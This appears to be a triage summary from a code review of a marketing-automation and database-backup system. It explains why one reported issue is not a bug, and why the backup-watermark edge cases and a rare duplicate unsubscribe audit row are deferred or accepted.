**Dropped (not a bug):** #16 — `checkFrequencyCap` is a `count(*)` read of already-sent actions, not a slot consumer; a no-recipient enrollment is `status='skipped'`, never counted, so it can't "cap a deliverable send".

**Deferred (documented):**
- #10 / #19 — incremental-backup watermark edges (row mutated mid-dump / tx-start `updated_at` committing late). The lookback fix changes the "idle incremental dumps 0" invariant, and a periodic **full** backup re-dumps everything and heals the gap — so it's a temporary incremental gap, not permanent loss. Needs a dump-start-watermark + `clock_timestamp()` trigger design with reworked tests.
- #17 — automation unsubscribe recording is a non-atomic check-then-act; a rare concurrent double-unsubscribe duplicates the audit row + activity note. The consent tag is still set correctly (no data loss, no consent error), it's not red-green testable, and it's in delicate engine code. Low value; left as an accepted residual.
